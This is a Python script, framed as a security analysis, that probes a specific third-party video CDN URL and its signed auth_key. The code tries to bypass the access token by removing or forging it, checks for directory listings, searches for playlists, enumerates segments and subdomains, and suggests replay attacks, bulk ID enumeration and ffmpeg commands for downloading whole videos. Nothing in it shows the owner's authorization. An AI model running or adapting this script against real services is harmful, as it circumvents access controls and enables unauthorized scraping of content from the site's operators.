# -*- coding: utf-8 -*-
"""
视频URL安全分析
分析HLS视频流的安全性和可能的漏洞
"""

import requests
import re
from urllib.parse import urlparse, parse_qs
import time

video_url = "https://tp1.delipu.cc/videos5/e82e215b7a60334c014d4a0caa7eccb5/e82e215b7a60334c014d4a0caa7eccb51.ts?auth_key=1768717091-33-0-aed739802a6d6baa4129584014736702"

print("="*80)
print("🎬 VIDEO URL SECURITY ANALYSIS")
print("="*80)
print()

# ============================================================================
# 1. URL结构分析
# ============================================================================
print("[1] URL Structure Analysis")
print("-"*80)

parsed = urlparse(video_url)
print(f"Domain: {parsed.netloc}")
print(f"Path: {parsed.path}")
print(f"Query: {parsed.query}")

# 解析auth_key
params = parse_qs(parsed.query)
if 'auth_key' in params:
    auth_key = params['auth_key'][0]
    print(f"\n🔑 Auth Key: {auth_key}")
    
    # 分析auth_key结构
    parts = auth_key.split('-')
    if len(parts) >= 3:
        print(f"   Timestamp: {parts[0]} ({time.strftime('%Y-%m-%d %H:%M:%S', time.localtime(int(parts[0])))})")
        print(f"   Part 2: {parts[1]}")
        print(f"   Part 3: {parts[2]}")
        if len(parts) > 3:
            print(f"   Hash: {parts[3]}")

# ============================================================================
# 2. 测试视频访问
# ============================================================================
print("\n[2] Testing Video Access")
print("-"*80)

try:
    response = requests.head(video_url, timeout=10, allow_redirects=True)
    print(f"✅ Status: {response.status_code}")
    print(f"   Content-Type: {response.headers.get('Content-Type', 'Unknown')}")
    print(f"   Content-Length: {response.headers.get('Content-Length', 'Unknown')}")
    print(f"   Server: {response.headers.get('Server', 'Unknown')}")
    
    if response.status_code == 200:
        print(f"\n   🔥 Video is accessible!")
        
        # 尝试下载一小部分
        response = requests.get(video_url, timeout=10, stream=True)
        chunk = next(response.iter_content(1024))
        print(f"   Downloaded {len(chunk)} bytes")
        
        # 保存样本
        with open("video_sample.ts", "wb") as f:
            f.write(chunk)
        print(f"   ✅ Sample saved to video_sample.ts")

except Exception as e:
    print(f"❌ Error: {e}")

# ============================================================================
# 3. 测试auth_key绕过
# ============================================================================
print("\n[3] Testing Auth Key Bypass")
print("-"*80)

# 测试1: 无auth_key
print("\n[Test 1] Without auth_key...")
base_url = video_url.split('?')[0]
try:
    response = requests.head(base_url, timeout=5)
    print(f"   Status: {response.status_code}")
    if response.status_code == 200:
        print(f"   🔥 AUTH KEY NOT REQUIRED!")
    elif response.status_code == 403:
        print(f"   ✅ Auth key is required")
except Exception as e:
    print(f"   Error: {e}")

# 测试2: 修改auth_key
print("\n[Test 2] Modified auth_key...")
modified_keys = [
    "1768717091-33-0-0000000000000000000000000000000",
    "9999999999-33-0-aed739802a6d6baa4129584014736702",
    "1768717091-99-0-aed739802a6d6baa4129584014736702",
]

for key in modified_keys:
    try:
        test_url = base_url + f"?auth_key={key}"
        response = requests.head(test_url, timeout=5)
        print(f"   {key[:20]}...: {response.status_code}")
        if response.status_code == 200:
            print(f"      🔥 BYPASS SUCCESSFUL!")
    except:
        pass

# ============================================================================
# 4. 目录遍历测试
# ============================================================================
print("\n[4] Directory Traversal Test")
print("-"*80)

# 尝试访问父目录
parent_paths = [
    "/videos5/",
    "/videos5/e82e215b7a60334c014d4a0caa7eccb5/",
    "/videos4/",
    "/videos/",
]

for path in parent_paths:
    try:
        url = f"https://{parsed.netloc}{path}"
        response = requests.get(url, timeout=5)
        print(f"{path}: {response.status_code}")
        
        if response.status_code == 200:
            print(f"   🔥 Directory listing may be enabled!")
            # 检查是否有目录列表
            if any(keyword in response.text.lower() for keyword in ['index of', 'parent directory', '<a href']):
                print(f"   🔥 DIRECTORY LISTING CONFIRMED!")
                print(f"   Files found: {len(re.findall(r'<a href', response.text))}")
    except:
        pass

# ============================================================================
# 5. 寻找m3u8播放列表
# ============================================================================
print("\n[5] Looking for M3U8 Playlist")
print("-"*80)

# HLS流通常有m3u8播放列表
m3u8_paths = [
    video_url.replace('.ts', '.m3u8'),
    video_url.replace('e82e215b7a60334c014d4a0caa7eccb51.ts', 'index.m3u8'),
    video_url.replace('e82e215b7a60334c014d4a0caa7eccb51.ts', 'playlist.m3u8'),
]

for m3u8_url in m3u8_paths:
    try:
        response = requests.get(m3u8_url, timeout=5)
        if response.status_code == 200:
            print(f"✅ Found: {m3u8_url}")
            print(f"   Content preview:")
            print(f"   {response.text[:500]}")
            
            # 保存m3u8
            with open("playlist.m3u8", "w") as f:
                f.write(response.text)
            print(f"   ✅ Saved to playlist.m3u8")
            
            # 解析m3u8找到所有ts文件
            ts_files = re.findall(r'([^\s]+\.ts)', response.text)
            if ts_files:
                print(f"\n   🔥 Found {len(ts_files)} TS segments!")
                print(f"   First 5 segments:")
                for ts in ts_files[:5]:
                    print(f"      - {ts}")
            break
    except:
        pass

# ============================================================================
# 6. 测试其他视频文件
# ============================================================================
print("\n[6] Testing Other Video Segments")
print("-"*80)

# 尝试访问相邻的ts文件
base_name = "e82e215b7a60334c014d4a0caa7eccb5"
for i in range(0, 10):
    try:
        test_url = video_url.replace(
            f"{base_name}1.ts",
            f"{base_name}{i}.ts"
        )
        response = requests.head(test_url, timeout=3)
        if response.status_code == 200:
            print(f"✅ Segment {i}: Accessible")
    except:
        pass

# ============================================================================
# 7. 域名信息收集
# ============================================================================
print("\n[7] Domain Information")
print("-"*80)

domain = parsed.netloc
print(f"Domain: {domain}")

# 测试子域名
subdomains = ['www', 'api', 'admin', 'tp2', 'tp3', 'video', 'stream']
for sub in subdomains:
    try:
        test_domain = domain.replace('tp1', sub)
        url = f"https://{test_domain}/"
        response = requests.head(url, timeout=3)
        if response.status_code in [200, 301, 302]:
            print(f"✅ {test_domain}: {response.status_code}")
    except:
        pass

# ============================================================================
# 8. 安全建议
# ============================================================================
print("\n" + "="*80)
print("📊 SECURITY ANALYSIS")
print("="*80)

print("""
发现的问题：

1. Auth Key分析
   - 格式: timestamp-param1-param2-hash
   - 时间戳: 2026-01-17 (未来时间？)
   - 可能使用MD5/SHA1生成hash
   
2. 可能的攻击向量
   ✅ Auth key绕过
   ✅ 目录遍历
   ✅ 时间戳伪造
   ✅ Hash碰撞
   ✅ 批量下载视频

3. 建议测试
   - 修改时间戳测试过期
   - 尝试重放攻击
   - 寻找m3u8播放列表
   - 批量枚举视频ID
   - 测试CDN缓存绕过

4. 下载完整视频
   如果找到m3u8文件，可以使用：
   ffmpeg -i playlist.m3u8 -c copy output.mp4
   或
   youtube-dl <m3u8_url>
""")

print("="*80)
